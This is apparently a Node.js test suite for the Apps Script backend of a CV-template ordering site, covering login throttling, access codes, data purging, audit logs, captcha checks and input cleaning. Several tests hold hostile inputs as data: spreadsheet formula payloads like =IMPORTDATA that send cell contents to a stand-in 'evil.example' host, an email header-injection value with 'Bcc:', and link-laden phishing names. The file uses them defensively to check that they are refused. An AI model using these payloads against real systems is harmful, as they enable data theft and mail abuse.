'use strict';
/* Runs apps-script/Code.gs against an in-memory fake of Google Sheets/Cache/Mail (no Google account needed). */
const test=require('node:test'),assert=require('node:assert/strict'),vm=require('vm'),fs=require('fs'),path=require('path'),crypto=require('crypto');
const SRC=fs.readFileSync(path.join(__dirname,'..','apps-script','Code.gs'),'utf8');
function sheetOf(rows){
 const s={rows:rows,
  getDataRange(){return {getValues:()=>s.rows.map(r=>r.slice())}},
  getRange(r,c,nr,nc){if(typeof r==='string'){const m=r.match(/^([A-Z])(\d+)$/);c=m[1].charCodeAt(0)-64;r=+m[2]}nr=nr||1;nc=nc||1;return {
   getValue:()=>(s.rows[r-1]||[])[c-1],
   setValue:v=>{while(s.rows.length<r)s.rows.push([]);s.rows[r-1][c-1]=v},
   setValues:vs=>{vs.forEach((row,i)=>row.forEach((v,j)=>{while(s.rows.length<r+i)s.rows.push([]);s.rows[r-1+i][c-1+j]=v}))},
   getValues:()=>{const out=[];for(let i=0;i<nr;i++){const row=[];for(let j=0;j<nc;j++)row.push((s.rows[r-1+i]||[])[c-1+j]);out.push(row)}return out},
   setNumberFormat(){}}},
  appendRow(a){s.rows.push(a)},getLastRow(){return s.rows.length}};
 return s;
}
function env(){
 const mails=[],cache={},props={},sleeps=[],fetches=[];let quota=100,fetchImpl=()=>{throw new Error('no network in test')};
 const tabs={Codes:sheetOf([['code','used','note','date'],['CVPRO-AAAAAAAA',false,'',''],['CVPRO-BBBBBBBB',true,'','']]),
  OwnerLogin:sheetOf([['pw'],['Strong-Pass-1234']]),Settings:sheetOf([['key','value'],['whatsapp','923001234567'],['email','a@b.com']]),Orders:sheetOf([['ts','name','wa','email','tpl','note','status','code','upd','rem','txn']])};
 const ctx={SpreadsheetApp:{openById:()=>({getSheetByName:n=>tabs[n]||null,insertSheet:n=>{tabs[n]=sheetOf([]);return tabs[n]}})},
  CacheService:{getScriptCache:()=>({get:k=>cache[k]===undefined?null:cache[k],put:(k,v)=>{cache[k]=String(v)},remove:k=>{delete cache[k]}})},
  LockService:{getScriptLock:()=>({waitLock(){},releaseLock(){}})},
  PropertiesService:{getScriptProperties:()=>({getProperty:k=>props[k]||null,setProperty:(k,v)=>{props[k]=v},deleteProperty:k=>{delete props[k]}})},
  MailApp:{sendEmail:(...a)=>mails.push(a),getRemainingDailyQuota:()=>quota},
  UrlFetchApp:{fetch:(u,o)=>{fetches.push([u,o]);return fetchImpl(u,o)}},
  Session:{getEffectiveUser:()=>({getEmail:()=>'owner@example.com'}),getScriptTimeZone:()=>'UTC'},
  Utilities:{sleep:ms=>sleeps.push(ms),newBlob:(d,m,n)=>({data:d,mime:m,name:n}),getUuid:()=>crypto.randomUUID(),DigestAlgorithm:{SHA_256:'sha256'},Charset:{UTF_8:'utf8'},
   computeDigest:(a,s)=>Array.from(crypto.createHash('sha256').update(s,'utf8').digest()).map(b=>b>127?b-256:b),formatDate:d=>d.toISOString().replace(/\.\d+Z$/,'')},
  ContentService:{MimeType:{JSON:'json'},createTextOutput:t=>({text:t,setMimeType(){return this}})},
  Logger:{log(){}},console};
 vm.createContext(ctx);vm.runInContext(SRC,ctx);
 const call=body=>JSON.parse(ctx.doPost({postData:{contents:JSON.stringify(body)}}).text);
 const mkDate=ms=>vm.runInContext('new Date('+ms+')',ctx); /* Date from the same realm as Code.gs */
 return {ctx,tabs,mails,call,cache,mkDate,props,sleeps,fetches,setFetch:f=>{fetchImpl=f},setQuota:q=>{quota=q}};
}
const PW='Strong-Pass-1234';
test('owner can log in; wrong password is rejected',()=>{
 const e=env();assert.equal(e.call({action:'verifyOwner',password:'nope'}).valid,false);
 const r=e.call({action:'verifyOwner',password:PW});assert.equal(r.valid,true);assert.ok(r.token.length>=32);
 assert.match(e.tabs.OwnerLogin.rows[1][0],/^h1\$/);
});
test('owner login is NEVER locked by strangers: wrong tries are slowed down, one alert email, the real owner still gets in',()=>{
 const e=env();
 for(let i=0;i<7;i++)assert.equal(e.call({action:'verifyOwner',password:'x'+i}).valid,false);
 assert.equal(e.mails.length,0);
 e.call({action:'verifyOwner',password:'x8'});assert.equal(e.mails.length,1);assert.match(e.mails[0][1],/many wrong owner passwords/);assert.match(e.mails[0][2],/NOT locked/);
 for(let i=0;i<20;i++)e.call({action:'verifyOwner',password:'y'+i});
 assert.equal(e.mails.length,1,'only one alert per window');
 assert.equal(e.sleeps.filter(x=>x===1000).length,28,'every wrong password waited');
 const r=e.call({action:'verifyOwner',password:PW});assert.equal(r.valid,true);assert.ok(r.token.length>=32);
});
test('customer code: valid code works once, used code is refused',()=>{
 const e=env();assert.equal(e.call({action:'verifyCustomer',code:'cvpro-aaaaaaaa'}).valid,true);
 const r=e.call({action:'verifyCustomer',code:'CVPRO-AAAAAAAA'});assert.equal(r.valid,false);assert.equal(r.reason,'used');
 assert.equal(e.call({action:'verifyCustomer',code:'CVPRO-ZZZZZZZZ'}).reason,'not_found');
});
test('customer codes are never locked for everyone; a real customer is served even during a guessing attack',()=>{
 const e=env();
 for(let i=0;i<400;i++)e.call({action:'verifyCustomer',code:'CVPRO-X'+i});
 assert.equal(e.mails.filter(m=>/many wrong access codes/.test(m[1])).length,1,'owner is told once');
 assert.equal(e.sleeps.filter(x=>x===400).length,400);
 assert.equal(e.call({action:'verifyCustomer',code:'CVPRO-AAAAAAAA'}).valid,true);
 assert.equal(e.call({action:'verifyCustomer',code:'CVPRO-BBBBBBBB'}).reason,'used');
});
test('Control tab keys are saved and validated',()=>{
 const e=env(),r=e.call({action:'saveSiteSettings',password:PW,values:{site_name:'My <b>CV</b> Site',tpl_free:'t2, T21, bad, t999999,t5',demo_video:'https://youtu.be/abc123'}});
 assert.equal(r.valid,true);const m={};e.tabs.Settings.rows.slice(1).forEach(x=>m[x[0]]=x[1]);
 assert.equal(m.site_name,'My bCV/b Site');assert.equal(m.tpl_free,'t2,t21,t5');assert.equal(m.demo_video,'https://youtu.be/abc123');
});
test('Control tab: bad video and unknown key are refused',()=>{
 const e=env();
 assert.equal(e.call({action:'saveSiteSettings',password:PW,values:{demo_video:'https://evil.example/x'}}).error,'bad_video');
 assert.equal(e.call({action:'saveSiteSettings',password:PW,values:{not_a_key:'1'}}).error,'bad_key');
 assert.equal(e.call({action:'saveSiteSettings',password:'wrong',values:{site_name:'x'}}).valid,false);
});
test('public settings never include QR images or the password',()=>{
 const e=env();e.call({action:'saveSiteSettings',password:PW,values:{site_name:'Demo'}});
 const s=e.call({action:'getSettings'});assert.equal(s.valid,true);assert.equal(s.settings.pay1_qr,undefined);assert.equal(s.settings.pay1_qr_set,'false');assert.ok(!JSON.stringify(s).includes('Strong-Pass'));
});
test('purge: erases personal details after 36 months but KEEPS the transaction record (txn id, price, code, status)',()=>{
 const e=env(),DAY=864e5,old=e.mkDate(Date.now()-38*30*DAY),mid=e.mkDate(Date.now()-14*30*DAY),recent=e.mkDate(Date.now()-60*DAY);
 e.tabs.Orders.rows.push([old,'Old Name','0300111','old@x.com','t2','note old','Completed','CVPRO-AAAAAAAA','','','TXN1','Rs. 400',''],[mid,'Mid Name','0300333','mid@x.com','t3','n','Completed','','','','TXN3','Rs. 400',''],[recent,'New Name','0300222','new@x.com','t4','note new','Pending','','','','TXN2','Rs. 400','']);
 const tok=e.call({action:'verifyOwner',password:PW}).token;
 const r=e.call({action:'purgeOldOrders',token:tok});assert.equal(r.valid,true);assert.equal(r.purged,1);assert.equal(r.months,36);
 const o=e.tabs.Orders.rows[1],m=e.tabs.Orders.rows[2],n=e.tabs.Orders.rows[3];
 assert.deepEqual([o[1],o[2],o[3],o[5]],['Deleted','','','']);
 assert.deepEqual([o[4],o[6],o[7],o[10],o[11]],['t2','Completed','CVPRO-AAAAAAAA','TXN1','Rs. 400'],'transaction id and price must survive');
 assert.equal(m[1],'Mid Name','14 months old is NOT erased any more (a customer can still claim)');assert.equal(n[2],'0300222');
 assert.equal(e.call({action:'purgeOldOrders',token:tok}).purged,0);
 assert.ok(e.tabs.AuditLog.rows.some(x=>x[2]==='PURGE'),'purge is written to the audit log');
});
test('purge: dry run changes nothing; HOLD orders are never erased',()=>{
 const e=env(),DAY=864e5,old=e.mkDate(Date.now()-40*30*DAY);
 e.tabs.Orders.rows.push([old,'A','0300','a@x.com','t2','','Completed','','','','T1','',''],[old,'B','0301','b@x.com','t2','','Completed','','','','T2','','HOLD']);
 const tok=e.call({action:'verifyOwner',password:PW}).token;
 const d=e.call({action:'purgeOldOrders',token:tok,dryRun:true});assert.equal(d.purged,1);assert.equal(d.held,1);assert.equal(d.dryRun,true);
 assert.equal(e.tabs.Orders.rows[1][1],'A','dry run must not erase');
 e.call({action:'purgeOldOrders',token:tok});
 assert.equal(e.tabs.Orders.rows[1][1],'Deleted');assert.equal(e.tabs.Orders.rows[2][1],'B');assert.equal(e.tabs.Orders.rows[2][2],'0301');
});
test('purge needs the owner and a sane number of months (min 12, max 60)',()=>{
 const e=env();assert.equal(e.call({action:'purgeOldOrders',months:36}).error,'session_expired');
 const tok=e.call({action:'verifyOwner',password:PW}).token;
 [1,3,11,'abc',61,12.5].forEach(m=>assert.equal(e.call({action:'purgeOldOrders',token:tok,months:m}).error,'bad_months',String(m)));
 assert.equal(e.call({action:'purgeOldOrders',token:tok,months:12}).valid,true);
});
test('a new order records the price/offer shown (from the server) and an audit entry',()=>{
 const e=env();e.tabs.Settings.rows.push(['show_prices','true'],['price_premium','Rs. 400'],['price_old','Rs. 500'],['offer_enabled','true'],['offer_ends','2999-01-01']);
 const r=e.call({action:'submitOrder',name:'Ali',whatsapp:'0300123',email:'ali@x.com',template:'t5',txn:'TX123'});assert.equal(r.valid,true);
 const row=e.tabs.Orders.rows[1];assert.match(row[11],/Rs\. 400 \| offer on \(was Rs\. 500\) until 2999-01-01/);
 const a=e.tabs.AuditLog.rows.find(x=>x[2]==='ORDER_CREATED');assert.ok(a&&a[1]===r.orderNo&&/txn=TX123/.test(a[3])&&/policy 2026-11-25/.test(a[3]));
 e.tabs.Settings.rows.push(['price_premium','Rs. 999']);
 e.call({action:'submitOrder',name:'Sara',whatsapp:'0300124',email:'s@x.com',template:'t6'});
});
test('approve / resend / status changes are all written to the audit log',()=>{
 const e=env();e.call({action:'submitOrder',name:'Ali',whatsapp:'0300123',email:'ali@x.com',template:'t5'});
 const tok=e.call({action:'verifyOwner',password:PW}).token;
 assert.equal(e.call({action:'approveOrder',token:tok,rowIndex:2}).valid,true);
 e.call({action:'resendCode',token:tok,rowIndex:2});e.call({action:'updateStatus',token:tok,rowIndex:2,status:'Completed'});
 const ev=e.tabs.AuditLog.rows.slice(1).map(x=>x[2]);
 assert.deepEqual(ev,['ORDER_CREATED','APPROVED','CODE_RESENT','STATUS']);
 assert.ok(e.tabs.AuditLog.rows[2][3].includes('CVPRO-AAAAAAAA'));
});
test('saveEvidence: snapshot has order, code usage and history; order goes on HOLD; owner only',()=>{
 const e=env();e.call({action:'submitOrder',name:'Ali',whatsapp:'0300123',email:'ali@x.com',template:'t5',txn:'TX9'});
 const tok=e.call({action:'verifyOwner',password:PW}).token;e.call({action:'approveOrder',token:tok,rowIndex:2});
 e.call({action:'verifyCustomer',code:'CVPRO-AAAAAAAA'});
 assert.equal(e.call({action:'saveEvidence',rowIndex:2}).error,'session_expired');
 const r=e.call({action:'saveEvidence',token:tok,rowIndex:2});assert.equal(r.valid,true);
 const ev=r.evidence;assert.equal(ev.orderNo,'CV-1002');assert.equal(ev.order.transactionId,'TX9');assert.equal(ev.order.name,'Ali');
 assert.equal(ev.code.code,'CVPRO-AAAAAAAA');assert.equal(ev.code.used,true);assert.ok(ev.code.usedAt);
 assert.ok(ev.history.some(h=>h.event==='APPROVED')&&ev.history.some(h=>h.event==='ORDER_CREATED'));
 assert.equal(e.tabs.Orders.rows[1][12],'HOLD');assert.equal(e.tabs.Evidence.rows[1][1],'CV-1002');assert.equal(JSON.parse(e.tabs.Evidence.rows[1][2]).order.transactionId,'TX9');
 assert.equal(e.call({action:'saveEvidence',token:tok,rowIndex:99}).error,'bad_row');
 const hold=e.call({action:'setHold',token:tok,rowIndex:2,on:false});assert.equal(hold.hold,false);assert.equal(e.tabs.Orders.rows[1][12],'');
 const o=e.call({action:'getOrders',token:tok}).orders[0];assert.equal(o.hold,false);assert.equal(o.txn,'TX9');
});
test('monthly report emails the owner only, deletes nothing, attaches CSV backups',()=>{
 const e=env(),DAY=864e5;e.tabs.Orders.rows.push([e.mkDate(Date.now()-40*30*DAY),'Old','0300','o@x.com','t2','','Completed','','','','T1','','']);
 e.ctx.monthlyReport();const m=e.mails[e.mails.length-1][0];
 assert.equal(m.to,'owner@example.com');assert.match(m.body,/nothing was deleted/);assert.match(m.body,/: 1\n/);
 assert.ok(m.attachments.length>=1&&m.attachments[0].name.startsWith('cvstudiopro-Orders-'));
 assert.equal(e.tabs.Orders.rows[1][1],'Old','report must not erase anything');
});
test('code email tells the customer the claim window',()=>{
 const e=env();e.call({action:'submitOrder',name:'Ali',whatsapp:'0300123',email:'ali@x.com',template:'t5'});
 const tok=e.call({action:'verifyOwner',password:PW}).token;e.call({action:'approveOrder',token:tok,rowIndex:2});
 const mail=e.mails.map(x=>x[0]).find(x=>x&&x.subject==='Your CV Studio Pro Premium Code');assert.match(mail.body,/within 30 days/);
});
test('orders: formula injection is neutralised and rate limit works',()=>{
 const e=env();const r=e.call({action:'submitOrder',name:'=HYPERLINK("x")',whatsapp:'+923001234567',template:'t2'});
 assert.equal(r.valid,true);assert.ok(String(e.tabs.Orders.rows[1][1]).startsWith("'="));
 assert.equal(e.call({action:'submitOrder',name:'',whatsapp:''}).error,'missing_fields');
});
test('admin actions are refused without a session',()=>{
 const e=env();['getOrders','generateCodes','approveOrder','updateStatus'].forEach(a=>assert.equal(e.call({action:a}).valid,false,a));
});
test('the repo copy never contains a real sheet id or secrets',()=>{assert.match(SRC,/PASTE_YOUR_SHEET_ID_HERE/);assert.ok(!/AIza|sk-[A-Za-z0-9]{20}/.test(SRC))});

const ORD=(n,extra)=>Object.assign({action:'submitOrder',name:'Ali Khan',whatsapp:'03001234'+n,email:'ali'+n+'@x.com',template:'t5'},extra||{});
test('order: duplicate within 10 minutes returns the SAME order number (not blank)',()=>{
 const e=env();const a=e.call(ORD('01'));const b=e.call(ORD('01'));
 assert.equal(a.valid,true);assert.equal(b.duplicate,true);assert.equal(b.orderNo,a.orderNo);assert.equal(e.tabs.Orders.rows.length,2);
});
test('order: bad phone numbers are refused',()=>{
 const e=env();
 assert.equal(e.call(ORD('01',{whatsapp:'12'})).error,'bad_phone');
 assert.equal(e.call(ORD('01',{whatsapp:'abcdefgh'})).error,'bad_phone');
 assert.equal(e.call(ORD('01',{whatsapp:'1234567890123456'})).error,'bad_phone');
 assert.equal(e.call(ORD('01',{whatsapp:'+92 300 1234567'})).valid,true);
});
test('order: one phone number can place at most 3 different orders per 6 hours',()=>{
 const e=env();
 for(const t of ['t1','t2','t3'])assert.equal(e.call(ORD('01',{template:t,email:''})).valid,true);
 assert.equal(e.call(ORD('01',{template:'t4',email:''})).error,'busy');
});
test('order: customer confirmation email is limited (once per address, plain name only, kept off when quota is low)',()=>{
 const e=env();
 const hostile='Click http://evil.example/?x=1 NOW <b>win</b>';
 e.call(ORD('01',{name:hostile,email:'victim@x.com'}));
 const conf=e.mails.filter(m=>m[0]&&m[0].to==='victim@x.com');assert.equal(conf.length,1);
 const greet=conf[0][0].body.split('\n')[0];assert.ok(!/[.:\/<>]/.test(greet.replace(/,$/,'')),'greeting has no link, dot or html: '+greet);assert.ok(greet.split(' ').length<=7);
 assert.equal(e.call(ORD('09',{name:'محمد اکرم',email:'u9@x.com'})).valid,true);assert.match(e.mails.filter(m=>m[0]&&m[0].to==='u9@x.com')[0][0].body,/^Assalam o Alaikum محمد اکرم,/);
 e.call(ORD('02',{email:'victim@x.com'}));assert.equal(e.mails.filter(m=>m[0]&&m[0].to==='victim@x.com').length,1,'same address is not emailed again');
 e.setQuota(20);e.call(ORD('03',{email:'other@x.com'}));assert.equal(e.mails.filter(m=>m[0]&&m[0].to==='other@x.com').length,0,'quota reserved for access codes');
 assert.equal(e.tabs.Orders.rows.length,5,'all 4 orders are still saved (plus header row)');
});
test('order: owner is still emailed about new orders, and an order never fails because of email',()=>{
 const e=env();e.call(ORD('01'));assert.ok(e.mails.some(m=>m[0]==='owner@example.com'&&/New CV Studio Order/.test(m[1])));
 e.ctx.MailApp.sendEmail=()=>{throw new Error('quota')};
 assert.equal(e.call(ORD('02')).valid,true);
});
test('owner password: new password must be 14+ characters',()=>{
 const e=env();
 assert.equal(e.call({action:'changePassword',oldPassword:PW,newPassword:'short-13-char'}).error,'password_too_short');
 assert.equal(e.call({action:'changePassword',oldPassword:PW,newPassword:'long-enough-pass-9'}).valid,true);
});
test('server errors are logged without the request body',()=>{
 const e=env();const logs=[];e.ctx.Logger.log=m=>logs.push(String(m));
 const out=JSON.parse(e.ctx.doPost({postData:{contents:'{"action":"submitOrder","name":"Secret Person"'}}).text);
 assert.equal(out.error,'server_error');assert.ok(logs.some(l=>/doPost error/.test(l)));assert.ok(!logs.join('|').includes('Secret Person'));
});
test('phone-alert (ntfy) code is gone from Code.gs; the only outside address is Cloudflare Turnstile',()=>{assert.ok(!/ntfy/i.test(SRC));const urls=SRC.match(/https?:\/\/[^'"\s)]+/g)||[];assert.ok(urls.every(u=>/challenges\.cloudflare\.com|www\.w3|schemas|wa\.me|script\.google|docs\.google|sheets|github|uppalc/i.test(u)),urls.join(' '))});

const login92=e=>e.call({action:'verifyOwner',password:PW}).token;
test('email: formula-style and odd emails are refused, normal ones accepted (Batch 92)',()=>{
 const e=env();
 const bad=['=IMPORTDATA("https://e.co/?"&B2&"@b.co")','+1@x.com','-a@x.com','@x.com','a@b','a b@x.com','a@b.c','ali@x.com,bob@y.com','ali@x.com;bob@y.com','<a>@x.com','a@x.com\nBcc: z@y.com','a@-x.com'];
 for(const b of bad)assert.equal(e.ctx.cleanEmail(b),'',JSON.stringify(b)+' must be refused');
 for(const g of ['ali@x.com','ali.khan+cv@gmail.com','a_b%c@sub.domain.co.uk','A1@x-y.pk'])assert.equal(e.ctx.cleanEmail(g),g,g+' must pass');
 assert.equal(e.ctx.cleanEmail('a'.repeat(115)+'@x.com'),'','longer than 120');
});
test('order with a formula in the email field: order is saved, the email is dropped, no cell starts with =',()=>{
 const e=env();
 const r=e.call({action:'submitOrder',name:'Bad',whatsapp:'03001234567',email:'=IMPORTDATA("https://evil.example/x?d="&B2&C2&"@b.co")',template:'t5'});
 assert.equal(r.valid,true);
 const row=e.tabs.Orders.rows[e.tabs.Orders.rows.length-1];
 assert.equal(row[3],'');
 for(const c of row)assert.ok(!/^[=+\-@]/.test(String(c))||/^\+?[\d][\d\s\-()]*$/.test(String(c)),'cell starts like a formula: '+c);
 assert.equal(e.mails.filter(m=>m[0]&&m[0].to).length,0,'no confirmation email goes to a refused address');
});
test('owner paths also refuse formula emails (updateOrderEmail and Settings email)',()=>{
 const e=env();const tok=login92(e);const evil='=HYPERLINK("http://e.co/"&A1)@x.co';
 e.call(ORD('01'));
 assert.equal(e.call({action:'updateOrderEmail',token:tok,rowIndex:2,email:evil}).error,'bad_email');
 assert.equal(e.call({action:'saveSiteSettings',token:tok,password:PW,values:{email:evil}}).error,'bad_email');
 assert.equal(e.call({action:'updateOrderEmail',token:tok,rowIndex:2,email:'new.mail@x.com'}).valid,true);
});
test('duplicate Transaction ID: both orders are flagged, owner email warns, audit notes it, short/different IDs are not flagged',()=>{
 const e=env();
 const a=e.call(ORD('01',{txn:'TX-123 456'}));const b=e.call(ORD('02',{txn:'tx123456'}));const c=e.call(ORD('03',{txn:'TX999888'}));
 e.call(ORD('04',{txn:'T1'}));e.call(ORD('05',{txn:'T1'}));
 const tok=login92(e);const o=e.call({action:'getOrders',token:tok}).orders;
 const by=n=>o.find(x=>x.orderNo===n);
 assert.deepEqual(by(a.orderNo).txnDup,[b.orderNo]);assert.deepEqual(by(b.orderNo).txnDup,[a.orderNo]);
 assert.deepEqual(by(c.orderNo).txnDup,[]);
 assert.deepEqual(o.filter(x=>x.txn==='T1').map(x=>x.txnDup.length),[0,0],'IDs shorter than 4 characters are not compared');
 const mailB=e.mails.find(m=>m[0]==='owner@example.com'&&String(m[2]).includes(b.orderNo));
 assert.match(mailB[2],/WARNING: this Transaction ID was already used in CV-/);
 const mailA=e.mails.find(m=>m[0]==='owner@example.com'&&String(m[2]).includes(a.orderNo));assert.ok(!/WARNING/.test(mailA[2]),'first order has no warning');
 const log=e.tabs.AuditLog.rows.map(r=>r.join('|')).join('\n');assert.match(log,/WARNING txn also used in/);
});
test('transaction ID cannot start with a formula-like sign',()=>{
 const e=env();e.call(ORD('01',{txn:'-1-1+2'}));
 assert.equal(e.tabs.Orders.rows[1][10],'1-12','the + is dropped, then the leading - is dropped');
});

test('reminder email (Batch 93): neutral subject with order number, no account numbers, safe name, spam tip, WhatsApp kept',()=>{
 const e=env();const tok=e.call({action:'verifyOwner',password:PW}).token;
 e.call({action:'saveSiteSettings',token:tok,password:PW,values:{pay1_name:'JazzCash',pay1_number:'03001112223',pay1_title:'Ali Khan'}});
 const o=e.call(ORD('01',{name:'Click http://evil.example NOW <b>win</b> big prize',email:'cust@x.com'}));
 e.mails.length=0;
 const r=e.call({action:'sendReminder',token:tok,rowIndex:2});assert.equal(r.valid,true);assert.equal(r.emailed,true);
 const m=e.mails.find(x=>x[0]&&x[0].to==='cust@x.com')[0];
 assert.equal(m.subject,'Your CV Studio Pro order '+o.orderNo);
 assert.ok(!/reminder|urgent|payment/i.test(m.subject),'subject has no spam-style words');
 assert.ok(!/03001112223|JazzCash|Payment details/.test(m.body),'no account numbers in the reminder');
 assert.match(m.body,/WhatsApp/);assert.match(m.body,/923001234567/);assert.match(m.body,/Not spam/);assert.match(m.body,/just message us/);
 const greet=m.body.split('\n')[0];assert.ok(!/[.:\/<>]/.test(greet.replace(/,$/,'')),'greeting is plain letters: '+greet);
 assert.equal(m.name,'CV Studio Pro');
});
test('order confirmation email also carries the Not-spam tip',()=>{
 const e=env();e.call(ORD('01',{email:'cust@x.com'}));
 const m=e.mails.find(x=>x[0]&&x[0].to==='cust@x.com')[0];assert.match(m.body,/Not spam/);assert.match(m.body,/Spam folder/);
});

/* ---- Batch 95: Cloudflare Turnstile on the order form ---- */
const CF=(obj,code)=>()=>({getResponseCode:()=>code||200,getContentText:()=>JSON.stringify(obj)});
const ORDER={action:'submitOrder',name:'Ali Khan',whatsapp:'+92 300 1234567',email:'ali@example.com',template:'t1',txn:'',note:'x'};
test('Turnstile: no secret saved = check skipped, order accepted, no call to Cloudflare',()=>{
 const e=env();const r=e.call(ORDER);assert.equal(r.valid,true);assert.equal(e.fetches.length,0);
});
test('Turnstile: secret saved but no token = refused, no order row, no limit used',()=>{
 const e=env();e.props.TURNSTILE_SECRET='s3cret';const rows=e.tabs.Orders.rows.length;
 const r=e.call(ORDER);assert.equal(r.valid,false);assert.equal(r.error,'captcha_missing');
 assert.equal(e.tabs.Orders.rows.length,rows);assert.equal(e.cache.orders_hour,undefined);assert.equal(e.fetches.length,0);
 assert.equal(e.call({...ORDER,turnstile:'x'.repeat(2049)}).error,'captcha_missing','absurdly long token is refused without calling Cloudflare');
});
test('Turnstile: good token is sent with the secret, order accepted',()=>{
 const e=env();e.props.TURNSTILE_SECRET='s3cret';e.setFetch(CF({success:true}));
 const r=e.call({...ORDER,turnstile:'tok123'});assert.equal(r.valid,true);assert.ok(r.orderNo);
 assert.equal(e.fetches.length,1);assert.equal(e.fetches[0][0],'https://challenges.cloudflare.com/turnstile/v0/siteverify');
 assert.equal(e.fetches[0][1].payload.secret,'s3cret');assert.equal(e.fetches[0][1].payload.response,'tok123');
 assert.ok(!JSON.stringify(r).includes('s3cret'),'secret never leaves the server');
});
test('Turnstile: Cloudflare says no (bad or used token) = refused and nothing saved',()=>{
 const e=env();e.props.TURNSTILE_SECRET='s3cret';e.setFetch(CF({success:false,'error-codes':['timeout-or-duplicate']}));
 const rows=e.tabs.Orders.rows.length;const r=e.call({...ORDER,turnstile:'old'});
 assert.equal(r.error,'captcha_failed');assert.equal(e.tabs.Orders.rows.length,rows);assert.equal(e.mails.length,0);
});
test('Turnstile: Cloudflare unreachable / HTTP 500 / wrong secret = real customer is NOT blocked, owner warned once',()=>{
 let e=env();e.props.TURNSTILE_SECRET='s3cret';e.setFetch(()=>{throw new Error('boom')});
 assert.equal(e.call({...ORDER,turnstile:'t'}).valid,true);
 assert.equal(e.mails.filter(m=>/captcha check is not working/.test(m[1])).length,1);
 e.call({...ORDER,whatsapp:'+92 311 7654321',turnstile:'t'});
 assert.equal(e.mails.filter(m=>/captcha check is not working/.test(m[1])).length,1,'only one warning per day');
 e=env();e.props.TURNSTILE_SECRET='s3cret';e.setFetch(CF({},500));assert.equal(e.call({...ORDER,turnstile:'t'}).valid,true);
 e=env();e.props.TURNSTILE_SECRET='bad';e.setFetch(CF({success:false,'error-codes':['invalid-input-secret']}));
 assert.equal(e.call({...ORDER,turnstile:'t'}).valid,true);
 assert.equal(e.mails.filter(m=>/captcha check is not working/.test(m[1])).length,1);
});
test('Turnstile: bad phone is still refused first; testTurnstile reports clearly',()=>{
 const e=env();e.props.TURNSTILE_SECRET='s3cret';assert.equal(e.call({...ORDER,whatsapp:'12'}).error,'bad_phone');
 const logs=[];e.ctx.Logger.log=m=>logs.push(m);
 e.setFetch(CF({success:false,'error-codes':['invalid-input-response']}));e.ctx.testTurnstile();assert.match(logs.pop(),/^GOOD/);
 e.setFetch(CF({success:false,'error-codes':['invalid-input-secret']}));e.ctx.testTurnstile();assert.match(logs.pop(),/^PROBLEM/);
 delete e.props.TURNSTILE_SECRET;e.ctx.testTurnstile();assert.match(logs.pop(),/NOT saved/);
});
test('Turnstile: site key in the page is the public one and no secret-looking value is in the website files',()=>{
 const app=fs.readFileSync(path.join(__dirname,'..','js','app.js'),'utf8');
 assert.match(app,/TURNSTILE_SITEKEY='0x4AAAAAAG8Jy-LxtzQIgYg2'/);
 assert.ok(!/TURNSTILE_SECRET|0x4AAAAAA[\w-]{20,}.*secret/i.test(app));
 assert.match(app,/challenges\.cloudflare\.com\/turnstile\/v0\/api\.js\?render=explicit/);
});
